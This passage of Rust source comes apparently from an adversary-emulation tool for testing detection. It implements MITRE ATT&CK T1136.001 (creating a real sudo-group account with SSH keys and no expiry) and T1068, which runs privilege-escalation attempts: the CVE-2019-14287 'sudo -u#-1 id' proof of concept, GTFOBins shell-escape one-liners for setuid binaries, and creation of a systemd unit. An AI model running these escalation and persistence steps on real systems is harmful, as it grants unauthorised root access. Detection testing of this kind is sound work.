            platforms: vec!["Linux".to_string()],
            permissions: vec!["root".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let username = config
                .parameters
                .get("username")
                .unwrap_or(&"signalbench_test".to_string())
                .clone();
            // val110 PKC-04: the published default 'password' plus sudo and no
            // expiry made the account an SSH-password route to root for the
            // whole run (and for good after an interrupt or --no-cleanup).
            let password = account_password(config.parameters.get("password"));
            if !plain_account_name(&username) {
                return Err(format!("username {username:?} is not a plain account name"));
            }

            if dry_run {
                info!("[DRY RUN] Would create REAL user account: {username}");
                info!("[DRY RUN] Would set password and add to sudo group");
                info!("[DRY RUN] Would generate SSH keys in /home/{username}/.ssh/");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: format!(
                        "DRY RUN: Would create REAL user account {username} with sudo access"
                    ),
                    artifacts: vec![format!("user:{username}")],
                    cleanup_required: false,
                });
            }

            // Check if running as root
            let uid = unsafe { libc::geteuid() };
            if uid != 0 {
                return Err(
                    "This technique requires root privileges to create real user accounts"
                        .to_string(),
                );
            }

            info!("Creating REAL local user account: {username}");

            // Check if user already exists
            let check_user = Command::new("id").arg(&username).output().await;

            if let Ok(output) = check_user {
                if output.status.success() {
                    return Err(format!("User {username} already exists on the system"));
                }
            }

            // A home that is there already is someone's: cleanup would remove it
            // with the account.
            let home = format!("/home/{username}");
            if fs::symlink_metadata(&home).is_ok() {
                return Err(format!("{home} already exists: nothing changed"));
            }

            // shadow-utils rewrites its /etc/*- backups on every account
            // command; save them first so cleanup can put them back.
            let backups = match save_shadow_backups(SHADOW_UTILS_BACKUPS) {
                Ok(dir) => Some(dir),
                Err(e) => {
                    warn!("Could not save the /etc/*- shadow-utils backups: {e}");
                    None
                }
            };
            // Puts them back when the run fails; "" or what to add to the Err.
            let put_back = |backups: &Option<String>| -> String {
                match backups.as_deref().map(put_back_shadow_backups) {
                    Some(Err(e)) => format!("; shadow-utils backups not put back: {e}"),
                    _ => String::new(),
                }
            };

            // Create user account with home directory
            info!("Creating user account {username} with home directory");
            run_record::register(format!("user:{username}"));
            if let Some(dir) = &backups {
                run_record::register(format!("shadow_backups:{dir}"));
            }
            let failure = match unused_uid(&AccountTools::system()).await.map(|uid| uid.to_string()) {
                Ok(uid) => match Command::whole("useradd")
                    .args(["-m", "-s", "/bin/bash", "-u", &uid, &username])
                    .limit(std::time::Duration::from_secs(60))
                    .status()
                    .await
                {
                    Ok(status) if status.success() => None,
                    Ok(status) => Some(format!("Failed to create user account {username} ({status})")),
                    Err(e) => Some(format!("Failed to execute useradd command: {e}")),
                },
                Err(e) => Some(e),
            };
            if let Some(mut e) = failure {
                // useradd that failed late, or was killed by the Ctrl-C this
                // Err comes from, may have made the account all the same.
                let tools = AccountTools::system();
                let mut gone = true;
                if account_listed(&tools.passwd_file, &username).unwrap_or(false) {
                    e = match cleanup_scope(remove_account(&tools, &username)).await {
                        Ok(()) => format!("{e}; the account it had made was removed"),
                        Err(r) => {
                            gone = false;
                            format!("{e}; removing {username} failed: {r}")
                        }
                    };
                }
                let left = put_back(&backups);
                if gone && left.is_empty() {
                    run_record::undone();
                }
                return Err(format!("{e}{left}"));
            }
            info!("[OK] User account {username} created successfully");

            // From here the account exists: any step that fails removes it
            // before execute returns.
            match self.set_up_account(&username, &password).await {
                Ok(message) => {
                    let mut artifacts = vec![format!("user:{username}")];
                    if let Some(dir) = backups {
                        artifacts.push(format!("shadow_backups:{dir}"));
                    }
                    Ok(SimulationResult {
                        technique_id: self.info().id,
                        success: true,
                        message,
                        artifacts,
                        cleanup_required: true,
                    })
                }
                Err(e) => {
                    let removed =
                        cleanup_scope(remove_account(&AccountTools::system(), &username)).await;
                    let gone = removed.is_ok();
                    let e = match removed {
                        Ok(()) => format!("{e}; account {username} removed"),
                        Err(r) => format!("{e}; removing {username} failed: {r}"),
                    };
                    let left = put_back(&backups);
                    if gone && left.is_empty() {
                        run_record::undone();
                    }
                    Err(format!("{e}{left}"))
                }
            }
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            if artifacts.iter().any(|a| a.starts_with("user:")) && unsafe { libc::geteuid() } != 0
            {
                return Err("Cleanup for this technique requires root privileges".to_string());
            }
            local_account_cleanup(&AccountTools::system(), artifacts).await
        })
    }
}

/// T1136.001's cleanup with its tools given (tests use stand-ins): each
/// `user:` account removed and checked, then the `shadow_backups:` saved by
/// execute put back.  Every step runs; any that failed makes it an Err, so
/// the runner reports the cleanup failed (val110 G-1: a surviving
/// sudo-group account printed "Cleanup completed successfully").
pub async fn local_account_cleanup(
    tools: &AccountTools,
    artifacts: &[String],
) -> Result<(), String> {
    let mut problems = Vec::new();
    for username in artifacts.iter().filter_map(|a| a.strip_prefix("user:")) {
        info!("Cleaning up user account: {username}");
        info!("Deleting user account {username} and home directory");
        match remove_account(tools, username).await {
            Ok(()) => {
                info!("[OK] Removed user account {username} and home directory");
                info!("[OK] Verified: User {username} no longer exists");
            }
            Err(e) => {
                warn!("[FAIL] {e}");
                problems.push(e);
            }
        }
    }
    for dir in artifacts
        .iter()
        .filter_map(|a| a.strip_prefix("shadow_backups:"))
    {
        match put_back_shadow_backups(dir) {
            Ok(()) => info!("[OK] Restored /etc/*- shadow-utils backups"),
            Err(e) => {
                warn!("[FAIL] Shadow-utils backup restore: {e}");
                problems.push(format!("shadow-utils backups: {e}"));
            }
        }
    }
    if problems.is_empty() {
        Ok(())
    } else {
        Err(problems.join("; "))
    }
}

impl LocalAccountCreation {
    /// Everything after useradd: expiry, password and lock, sudo group, SSH
    /// keys, permissions, a final check.  Returns the success message.
    async fn set_up_account(&self, username: &str, password: &str) -> Result<String, String> {
        // Disable password/account expiry - the real rogue-account
        // persistence pattern, keeping the account valid indefinitely
        // rather than falling to a distro's default expiry policy.
        info!("Disabling account expiry for {username} (chage -E -1)");
        match Command::whole("chage").args(["-E", "-1", username]).status().await {
            Ok(status) if status.success() => {
                info!("[OK] Disabled account expiry for {username}");
            }
            Ok(_) => warn!("[FAIL] chage failed to disable expiry for {username}"),
            Err(e) => warn!("chage not available: {e}"),
        }

        // Set the password and lock the account at once (usermod -L): the
        // telemetry is the same, and no password can log in as it (val110
        // PKC-04).
        info!("Setting password for {username}");
        set_password_and_lock(&AccountTools::system(), username, password)
            .await
            .map_err(|e| format!("Failed to set password and lock {username}: {e}"))?;
        info!("[OK] Password set for {username}");
        info!("[OK] Locked {username} (usermod -L)");

        // Add user to sudo/wheel group
        info!("Adding {username} to sudo group");

        // Try sudo group first (Debian/Ubuntu), then wheel (RedHat/CentOS)
        let mut sudo_added = Err("usermod could add it to neither".to_string());
        for group in &["sudo", "wheel"] {
            let status = Command::whole("usermod")
                .args(["-aG", group, username])
                .status()
                .await;

            match status {
                Ok(status) if status.success() => {
                    info!("[OK] Added {username} to {group} group for sudo access");
                    sudo_added = Ok(());
                    break;
                }
                Ok(_) => {}
                Err(e) => sudo_added = Err(format!("usermod not run: {e}")),
            }
        }

        if let Err(e) = &sudo_added {
            warn!("Could not add user to sudo/wheel group - may not have sudo access ({e})");
        }

        // Generate SSH key pair
        info!("Generating SSH key pair for {username}");
        let home_dir = format!("/home/{username}");
        let ssh_dir = format!("{home_dir}/.ssh");

        // Create .ssh directory and the keys as the account itself (as_user):
        // the home is the account's, so root does nothing in it by path.
        let keys_made = match as_user(username, &["mkdir", "-p", "-m", "700", &ssh_dir]).status().await {
            Ok(status) if status.success() => {
                // Generate SSH key pair
                let ssh_key_path = format!("{ssh_dir}/id_rsa");
                let comment = format!("{username}@signalbench_test");
                match as_user(
                    username,
                    &["ssh-keygen", "-t", "rsa", "-b", "2048", "-f", &ssh_key_path, "-N", "", "-C", &comment],
                )
                .status()
                .await
                {
                    Ok(status) if status.success() => {
                        info!("[OK] SSH key pair generated at {ssh_key_path}");
                        Ok(())
                    }
                    Ok(status) => Err(format!("ssh-keygen as {username}: {status}")),
                    Err(e) => Err(format!("ssh-keygen not run: {e}")),
                }
            }
            Ok(status) => Err(format!("mkdir {ssh_dir} as {username}: {status}")),
            Err(e) => Err(format!("mkdir {ssh_dir} not run: {e}")),
        };
        if let Err(e) = &keys_made {
            warn!("Failed to generate SSH keys: {e}");
        }

        // Set proper permissions
        info!("Setting proper permissions on home directory and .ssh folder");

        // Set ownership of home directory (-h: a link in it is never followed)
        let chown_cmd = format!("{username}:{username}");
        let owned = match Command::new("chown")
            .args(["-R", "-h", &chown_cmd, &home_dir])
            .status()
            .await
        {
            Ok(status) if status.success() => {
                info!("[OK] Set ownership of {home_dir} to {username}");
                Ok(())
            }
            Ok(status) => Err(format!("chown: {status}")),
            Err(e) => Err(format!("chown not run: {e}")),
        };
        if let Err(e) = &owned {
            warn!("Failed to set ownership of {home_dir}: {e}");
        }

        // Set permissions on .ssh directory
        if Path::new(&ssh_dir).exists() {
            let _ = as_user(username, &["chmod", "700", &ssh_dir]).status().await;
            let ssh_key_path = format!("{ssh_dir}/id_rsa");
            if Path::new(&ssh_key_path).exists() {
                let _ = as_user(username, &["chmod", "600", &ssh_key_path]).status().await;
            }
            let ssh_pubkey_path = format!("{ssh_dir}/id_rsa.pub");
            if Path::new(&ssh_pubkey_path).exists() {
                let _ = as_user(username, &["chmod", "644", &ssh_pubkey_path]).status().await;
            }
            info!("[OK] Set proper permissions on .ssh directory and keys");
        }

        // Verify account creation
        let verify = Command::new("id")
            .arg(username)
            .output()
            .await
            .map_err(|e| format!("Failed to verify user creation: {e}"))?;

        if !verify.status.success() {
            return Err(format!(
                "User {username} was created but verification failed"
            ));
        }

        let user_info = String::from_utf8_lossy(&verify.stdout);
        info!("Account verification: {}", user_info.trim());

        let message = account_message(username, &sudo_added, &keys_made, &owned);
        info!("{message}");
        Ok(message)
    }
}

/// T1136.001's result: [PARTIAL] when the group or the key -- what makes the
/// account worth having to an attacker -- did not come about.
fn account_message(
    username: &str,
    sudo_added: &Result<(), String>,
    keys_made: &Result<(), String>,
    owned: &Result<(), String>,
) -> String {
    let home = format!("/home/{username}");
    let whole = sudo_added.is_ok() && keys_made.is_ok();
    [
        format!(
            "{} REAL user account '{username}':",
            if whole { "Successfully created" } else { "[PARTIAL] Created" }
        ),
        format!("[OK] Account created with home directory: {home}"),
        "[OK] Password set (random unless given) and account locked".to_string(),
        step_line("Sudo access granted (added to sudo/wheel group)", sudo_added),
        step_line(&format!("SSH keys generated in {home}/.ssh/"), keys_made),
        step_line("Proper permissions set on home directory and .ssh folder", owned),
    ]
    .join("\n  ")
}

/// Whether a NOPASSWD command from `sudo -l` is one T1068 may run: the
/// program is one of a few system programs that change nothing, with no
/// wildcard in its arguments.  It used to be enough for the line to contain
/// one of their names: "id" is in /opt/app/invalidate, "ls" in tools.sh.
pub fn harmless_sudo_command(cmd: &str) -> bool {
    let program = cmd.split_whitespace().next().unwrap_or_default();
    let name = program
        .strip_prefix("/usr/bin/")
        .or_else(|| program.strip_prefix("/bin/"))
        .unwrap_or_default();
    matches!(name, "whoami" | "id" | "ls" | "cat" | "echo" | "true" | "false" | "pwd")
        && !cmd.contains(['*', '?', '[', ',', '!'])
}

/// The commands `sudo -l` says may be run without a password, as sudoers
/// has them: `    (root) NOPASSWD: SETENV: /usr/bin/id, PASSWD: /usr/bin/ls`
/// gives /usr/bin/id.  A tag holds for the commands after it as well.
fn nopasswd_commands(sudo_l: &str) -> Vec<String> {
    let mut found = Vec::new();
    for line in sudo_l.lines().map(str::trim) {
        // "(runas) list"
        let Some((_, list)) = line.strip_prefix('(').and_then(|l| l.split_once(") ")) else {
            continue;
        };
        let mut nopasswd = false;
        for mut command in list.split(", ").map(str::trim) {
            while let Some((tag, rest)) = command.split_once(':') {
                if tag.is_empty() || !tag.bytes().all(|b| b.is_ascii_uppercase() || b == b'_') {
                    break;
                }
                match tag {
                    "NOPASSWD" => nopasswd = true,
                    "PASSWD" => nopasswd = false,
                    _ => {}
                }
                command = rest.trim_start();
            }
            // `id ""` is id without arguments
            let command = command.strip_suffix(" \"\"").unwrap_or(command);
            if nopasswd && !command.is_empty() && command != "ALL" {
                found.push(command.to_string());
            }
        }
    }
    found
}

/// The shell-escape line T1068 runs for a setuid program found at `path`:
/// None for a name with no pattern here, Err for one that another user can
/// change.  Anybody may put a file named `env` into a directory of theirs
/// below /usr/local/bin and set its setuid bit; started by root it is root
/// (v1.10 rc 2, ACC-1).
fn gtfobin_line(path: &str) -> Option<Result<String, String>> {
    use std::os::unix::fs::MetadataExt;
    // Patterns are sourced from gtfobins.github.io published PoCs, each with
    // `timeout 1` so the spawned shell exits at once.  python runs isolated:
    // `-c` puts the current directory first on its module path otherwise
    // (python2 has no -I).
    let template = match Path::new(path).file_name()?.to_str()? {
        "find" => "timeout 1 {bin} . -name nonexistent -exec /bin/sh -p -c id \\; -quit",
        "awk" => "timeout 1 {bin} 'BEGIN { system(\"/bin/sh -p -c id\") }'",
        "python" => "timeout 1 {bin} -E -s -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\", \"-c\", \"id\")'",
        "python3" => "timeout 1 {bin} -I -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\", \"-c\", \"id\")'",
        "perl" => "timeout 1 {bin} -e 'exec \"/bin/sh\", \"-p\", \"-c\", \"id\"'",
        "env" => "timeout 1 {bin} /bin/sh -p -c id",
        "vim" => "timeout 1 {bin} -E -s -c ':!/bin/sh -p -c id' -c ':qa!' < /dev/null",
        "less" => "timeout 1 {bin} -c ':!/bin/sh -p -c id' /etc/profile < /dev/null",
        _ => return None,
    };
    let roots = || match fs::metadata(path) {
        Ok(m) if m.uid() == 0 => Ok(()),
        Ok(m) => Err(format!("it belongs to uid {}, not to root", m.uid())),
        Err(e) => Err(e.to_string()),
    };
    Some(
        trusted_program(Path::new(path))
            .and_then(|()| roots())
            .map(|()| template.replace("{bin}", &shell_line(&[path]))),
    )
}

pub struct PrivilegeEscalationExploit {}

#[async_trait]
impl AttackTechnique for PrivilegeEscalationExploit {
    fn info(&self) -> Technique {
        Technique {
            id: "T1068".to_string(),
            name: "Exploitation for Privilege Escalation".to_string(),
            description: "Performs REAL privilege escalation EXPLOITATION ATTEMPTS including SUID binary enumeration, systemd service creation attempts, writable cron files, active sudo command testing, Docker container operations, file permissions checks, and kernel vulnerability enumeration. This technique actively ATTEMPTS to exploit privilege escalation vectors - not just enumerate them. When writable systemd units are found, it creates test services and attempts daemon-reload. When Docker socket is accessible, it attempts container operations. When sudo NOPASSWD entries are found, it attempts to execute allowed commands. All operations are tracked and fully reversible via cleanup.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "log_file".to_string(),
                    description: "Path to save detailed privilege escalation exploitation log".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_privesc_exploit.log".to_string()),
                },
                TechniqueParameter {
                    name: "suid_scan".to_string(),
                    description: "Enable SUID binary enumeration".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "systemd_exploit".to_string(),
                    description: "ATTEMPT systemd unit exploitation if writable units found".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "cron_scan".to_string(),
                    description: "Enable writable cron file enumeration".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "sudo_exploit".to_string(),
                    description: "ATTEMPT sudo command execution if NOPASSWD entries found".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "docker_exploit".to_string(),
                    description: "ATTEMPT Docker container operations if socket accessible".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "kernel_check".to_string(),
                    description: "Enable kernel version vulnerability enumeration".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "hijack_checks".to_string(),
                    description: "Enable LD_PRELOAD writability EXPLOITATION, PATH world-writable scan, and direct /etc/sudoers writability test".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for SUID binary enumeration (find -perm -4000), systemd service file creation in /etc/systemd/system/, systemctl daemon-reload commands, systemctl start/enable commands, cron file enumeration, sudo -l execution, sudo NOPASSWD command testing, docker ps commands, docker run operations with privileged flags, Docker container creation, /etc/passwd and /etc/shadow read attempts, kernel version checks (uname -r), and privilege escalation exploitation attempts. EDR systems will detect: systemd service creation events, Docker socket abuse patterns, sudo privilege testing, and file system modifications in privileged directories.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let requested_log = config.parameters.get("log_file").cloned();
            let default_log = "/tmp/signalbench_privesc_exploit.log";
            let suid_scan = config
                .parameters
                .get("suid_scan")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";
            let systemd_exploit = config
                .parameters
                .get("systemd_exploit")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";
            let cron_scan = config
                .parameters
                .get("cron_scan")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";
            let sudo_exploit = config
                .parameters
                .get("sudo_exploit")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";
            let docker_exploit = config
                .parameters
                .get("docker_exploit")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";
            let kernel_check = config
                .parameters
                .get("kernel_check")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";
            let hijack_checks = config
                .parameters
                .get("hijack_checks")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";

            if dry_run {
                let log_file = requested_log.unwrap_or_else(|| default_log.to_string());
                info!("[DRY RUN] Would perform comprehensive privilege escalation EXPLOITATION:");
                info!("[DRY RUN] - SUID binaries enumeration: {suid_scan}");
                info!("[DRY RUN] - Systemd unit EXPLOITATION: {systemd_exploit}");
                info!("[DRY RUN] - Writable cron files scan: {cron_scan}");
                info!("[DRY RUN] - Sudo command EXPLOITATION: {sudo_exploit}");
                info!("[DRY RUN] - Docker socket EXPLOITATION: {docker_exploit}");
                info!("[DRY RUN] - Kernel vulnerability enumeration: {kernel_check}");
                info!("[DRY RUN] - LD_PRELOAD/PATH/sudoers hijack checks: {hijack_checks}");
                info!("[DRY RUN] - Log file: {log_file}");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform REAL privilege escalation EXPLOITATION"
                        .to_string(),
                    artifacts: vec![log_file],
                    cleanup_required: false,
                });
            }

            info!("Starting REAL privilege escalation EXPLOITATION - This will be detected by security tools!");

            // Create detailed log file
            let (log_file, mut log) = RunLog::create(requested_log.as_deref(), default_log)?;
            let mut artifacts = vec![log_file.clone()];

            writeln!(
                log,
                "======================================================================="
            )
            .unwrap();
            writeln!(
                log,
                "SignalBench Privilege Escalation EXPLOITATION - REAL ATTACK SIMULATION"
            )
            .unwrap();
            writeln!(
                log,
                "MITRE ATT&CK Technique: T1068 - Exploitation for Privilege Escalation"
            )
            .unwrap();
            writeln!(log, "Timestamp: {}", chrono::Local::now()).unwrap();
            writeln!(log, "User: {}", whoami::username()).unwrap();
            writeln!(
                log,
                "Hostname: {}",
                hostname::get().unwrap_or_default().to_string_lossy()
            )
            .unwrap();
            writeln!(
                log,
                "=======================================================================\n"
            )
            .unwrap();

            let mut findings = Vec::new();
            let mut suid_count = 0;
            let mut writable_systemd_count = 0;
            let mut writable_cron_count = 0;
            let mut sudo_privs_found = false;
            let mut docker_access = false;
            let mut passwd_readable = false;
            let mut shadow_readable = false;
            let mut systemd_service_created = false;
            let mut docker_container_ran = false;
            let mut sudo_commands_tested = Vec::new();

            // 0. CVE-2019-14287 PoC attempt
            // The canonical published PoC for T1068 sudo privilege escalation:
            // `sudo -u#-1 id` exploited sudo's RunAs handling on pre-1.8.28
            // versions by reinterpreting -1 as UID 0. The exec attempt is the
            // telemetry event regardless of whether the system is patched; on
            // patched sudo it fails with an authentication error that still
            // shows up in /var/log/auth.log as "user attempted -u#-1".
            writeln!(log, "\n[0] CVE-2019-14287 PoC ATTEMPT").unwrap();
            writeln!(log, "Command: sudo -u#-1 id").unwrap();
            writeln!(
                log,
                "---------------------------------------------------------------------"
            )
            .unwrap();
            info!("Attempting CVE-2019-14287 PoC: sudo -u#-1 id");
            match Command::new("sudo")
                .args(["-n", "-u#-1", "id"])
                .output()
                .await
            {
                Ok(out) => {
                    let stdout = String::from_utf8_lossy(&out.stdout);
                    let stderr = String::from_utf8_lossy(&out.stderr);
                    writeln!(
                        log,
                        "  exit={:?} stdout={} stderr={}",
                        out.status.code(),
                        stdout.trim(),
                        stderr.trim()
                    )
                    .unwrap();
                    if out.status.success() && stdout.trim().contains("uid=0") {
                        writeln!(log, "  [CRITICAL] CVE-2019-14287 succeeded - sudo is unpatched")
                            .unwrap();
                        findings.push("CVE-2019-14287 succeeded".to_string());
                        info!("[CRITICAL] CVE-2019-14287 sudo exploit succeeded");
                    } else {
                        info!(
                            "CVE-2019-14287 attempt completed (expected to fail on patched sudo)"
                        );
                    }
                }
                Err(e) => {
                    writeln!(log, "  sudo invocation failed: {e}").unwrap();
                }
            }

            // 1. Enumerate SUID binaries and invoke GTFOBin patterns
            if suid_scan {
                info!("Enumerating SUID binaries (find / -perm -4000)...");
                writeln!(log, "\n[1] SUID BINARY ENUMERATION + GTFOBin INVOCATION").unwrap();
                writeln!(log, "Command: find / -perm -4000 -type f 2>/dev/null").unwrap();
                writeln!(
                    log,
                    "---------------------------------------------------------------------"
                )
                .unwrap();

                // Optimised: Search common directories instead of entire filesystem for performance
                let search_paths = vec![
                    "/usr/bin",
                    "/usr/sbin",
                    "/usr/local/bin",
                    "/usr/local/sbin",
                    "/bin",
                    "/sbin",
                ];

                let mut suid_paths: Vec<String> = Vec::new();
                for search_path in &search_paths {
                    if Path::new(search_path).exists() {
                        let output = Command::new("find")
                            .args([search_path, "-perm", "-4000", "-type", "f"])
                            .stderr(std::process::Stdio::null())
                            .output()
                            .await;

                        if let Ok(output) = output {
                            let suid_binaries = String::from_utf8_lossy(&output.stdout);
                            for binary in suid_binaries.lines() {
                                if !binary.is_empty() {
                                    suid_count += 1;
                                    writeln!(log, "  [SUID] {binary}").unwrap();
                                    suid_paths.push(binary.to_string());
                                }
                            }
                        }
                    }
                }

                if suid_count > 0 {
                    findings.push(format!("{suid_count} SUID binaries found"));
                    info!("[OK] Found {suid_count} SUID binaries");
                } else {
                    writeln!(log, "  No SUID binaries found in common directories").unwrap();
                }

                // GTFOBin invocation phase. For each discovered SUID binary
                // whose basename matches a known GTFOBin pattern, fire the
                // canonical shell-escape invocation; the exec attempt is the
                // telemetry.  Only root's own programs are started: the
                // others are listed.
                let mut gtfobin_attempts = 0;
                for path in &suid_paths {
                    let basename = path.rsplit('/').next().unwrap_or(path);
                    if let Some(line) = gtfobin_line(path) {
                        let cmd = match line {
                            Ok(cmd) => cmd,
                            Err(e) => {
                                writeln!(log, "  SKIPPED: {path} not run ({e})").unwrap();
                                warn!("SUID {path} not run: {e}");
                                continue;
                            }
                        };
                        writeln!(log, "  GTFOBin attempt: {cmd}").unwrap();
                        info!("GTFOBin invocation on SUID {basename}");
                        match Command::new("/bin/sh")
                            .arg("-c")
                            .arg(format!("{cmd} < /dev/null > /dev/null 2>&1"))
                            .current_dir("/")
                            .output()
                            .await
                        {
                            Ok(out) => {
                                writeln!(
                                    log,
                                    "    -> exit={:?}",
                                    out.status.code()
                                )
                                .unwrap();
                                gtfobin_attempts += 1;
                            }
                            Err(e) => writeln!(log, "    -> spawn failed: {e}").unwrap(),
                        }
                    }
                }
                if gtfobin_attempts > 0 {
                    findings.push(format!(
                        "{gtfobin_attempts} GTFOBin SUID invocations attempted"
                    ));
                    info!(
                        "Attempted {gtfobin_attempts} GTFOBin shell-escape invocations on SUID binaries"
                    );
                }
            }

            // 2. ATTEMPT systemd unit exploitation
            if systemd_exploit {
                info!("Checking for writable systemd unit files and ATTEMPTING exploitation...");
                writeln!(log, "\n[2] SYSTEMD UNIT EXPLOITATION ATTEMPT").unwrap();
                writeln!(log, "Locations: /etc/systemd/system/, /lib/systemd/system/").unwrap();
                writeln!(
                    log,
                    "---------------------------------------------------------------------"
                )
                .unwrap();

                // First enumerate writable systemd directories
                let systemd_writable = Path::new("/etc/systemd/system").exists()
                    && fs::metadata("/etc/systemd/system")
                        .map(|m| !m.permissions().readonly())
                        .unwrap_or(false);

                if systemd_writable {
                    writeln!(
                        log,
                        "  [WRITABLE] /etc/systemd/system directory is writable"
                    )
                    .unwrap();
                    writable_systemd_count += 1;

                    // ATTEMPT to create test service
                    let service_file = "/etc/systemd/system/signalbench-test.service";
                    writeln!(log, "\n  ATTEMPTING to create test service: {service_file}").unwrap();
                    info!("Attempting to create systemd test service...");

                    let service_content = format!(
                        "[Unit]\n\
                        Description=SignalBench Privilege Escalation Test Service\n\
                        # MITRE ATT&CK T1068 - FOR TESTING ONLY\n\
                        # Created: {}\n\n\
                        [Service]\n\
                        Type=oneshot\n\
                        ExecStart=/bin/true\n\
                        RemainAfterExit=yes\n\n\
                        [Install]\n\
                        WantedBy=multi-user.target\n",
                        chrono::Local::now()
                    );

                    match install_new_file(Path::new(service_file), service_content.as_bytes(), 0o644) {
                        Ok(_) => {
                            writeln!(log, "  [OK] SUCCESS: Created service file {service_file}")
                                .unwrap();
                            info!("[OK] Created systemd service file");
                            systemd_service_created = true;
                            list_change(&mut artifacts, format!("systemd:{service_file}"));
                            findings.push("Systemd service created".to_string());

                            // ATTEMPT systemctl daemon-reload
                            writeln!(log, "\n  ATTEMPTING: systemctl daemon-reload").unwrap();
                            let reload_result = Command::new("systemctl")
                                .arg("daemon-reload")
                                .output()
                                .await;

                            match reload_result {
                                Ok(output) if output.status.success() => {
                                    writeln!(log, "  [OK] SUCCESS: daemon-reload completed")
                                        .unwrap();
                                    info!("[OK] systemctl daemon-reload successful");

                                    // ATTEMPT to start the service
                                    writeln!(
                                        log,
                                        "\n  ATTEMPTING: systemctl start signalbench-test"
                                    )
                                    .unwrap();
                                    // cleanup stops it whatever this says
                                    // (a systemctl killed after the start)
                                    list_change(&mut artifacts, "systemd:started:signalbench-test".to_string());
                                    let start_result = Command::new("systemctl")
                                        .args(["start", "signalbench-test"])
                                        .output()
                                        .await;

                                    match start_result {
                                        Ok(output) if output.status.success() => {
                                            writeln!(log, "  [OK] CRITICAL SUCCESS: Service started successfully!").unwrap();
                                            info!("[OK] CRITICAL: systemd service started - privilege escalation vector confirmed!");
                                            findings.push(
                                                "Systemd service STARTED (Critical!)".to_string(),
                                            );
                                        }
                                        Ok(output) => {
                                            let stderr = String::from_utf8_lossy(&output.stderr);
                                            writeln!(
                                                log,
                                                "  [FAIL] Service start failed: {stderr}"
                                            )
                                            .unwrap();
                                        }
                                        Err(e) => {
                                            writeln!(
                                                log,
                                                "  [FAIL] Could not execute systemctl start: {e}"
                                            )
                                            .unwrap();
                                        }
                                    }
                                }
                                Ok(output) => {
                                    let stderr = String::from_utf8_lossy(&output.stderr);
                                    writeln!(log, "  [FAIL] daemon-reload failed: {stderr}")
                                        .unwrap();
                                }
                                Err(e) => {
                                    writeln!(
                                        log,
                                        "  [FAIL] Could not execute systemctl daemon-reload: {e}"
                                    )
                                    .unwrap();
                                }
                            }
                        }
                        Err(e) => {
                            writeln!(log, "  [FAIL] FAILED to create service file: {e}").unwrap();
                            writeln!(log, "  (This is expected if not running as root)").unwrap();
                        }
                    }
                } else {
                    writeln!(log, "  /etc/systemd/system is not writable by current user").unwrap();
                    writeln!(log, "  (This is expected - systemd exploitation typically requires elevated privileges)").unwrap();
                }

                // Also check for any existing writable service files
                for systemd_path in &["/etc/systemd/system", "/lib/systemd/system"] {
                    if Path::new(systemd_path).exists() {
                        let output = Command::new("find")
                            .args([
                                systemd_path,
                                "-type",
                                "f",
                                "-writable",
                                "-name",
                                "*.service",
                            ])
                            .stderr(std::process::Stdio::null())
                            .output()
                            .await;

                        if let Ok(output) = output {
                            let writable_files = String::from_utf8_lossy(&output.stdout);
                            for file in writable_files.lines() {
                                if !file.is_empty() && !file.contains("signalbench-test") {
                                    writeln!(log, "  [WRITABLE] Existing service file: {file}")
                                        .unwrap();
                                }
                            }
                        }
                    }
                }

                if writable_systemd_count > 0 || systemd_service_created {
                    info!("[OK] Systemd exploitation attempt completed");
                }
            }

            // 3. Check for writable cron files
            if cron_scan {
                info!("Checking for writable cron files...");
                writeln!(log, "\n[3] WRITABLE CRON FILES").unwrap();
                writeln!(
                    log,
                    "Locations: /etc/cron.d/, /etc/crontab, /var/spool/cron/"
                )
                .unwrap();
                writeln!(
                    log,
                    "---------------------------------------------------------------------"
                )
                .unwrap();

                let mut writable_cron_files: Vec<String> = Vec::new();

                // Check /etc/crontab
                if Path::new("/etc/crontab").exists() {
                    let metadata = fs::metadata("/etc/crontab");
                    if let Ok(meta) = metadata {
                        use std::os::unix::fs::PermissionsExt;
                        let mode = meta.permissions().mode();
                        if mode & 0o002 != 0 {
                            // World writable
                            writable_cron_count += 1;
                            writeln!(log, "  [WRITABLE] /etc/crontab (permissions: {mode:o})")
                                .unwrap();
                            writable_cron_files.push("/etc/crontab".to_string());
                        }
                    }
                }

                // Check directories
                for cron_path in &["/etc/cron.d", "/var/spool/cron"] {
                    if Path::new(cron_path).exists() {
                        let output = Command::new("find")
                            .args([cron_path, "-type", "f", "-writable"])
                            .stderr(std::process::Stdio::null())
                            .output()
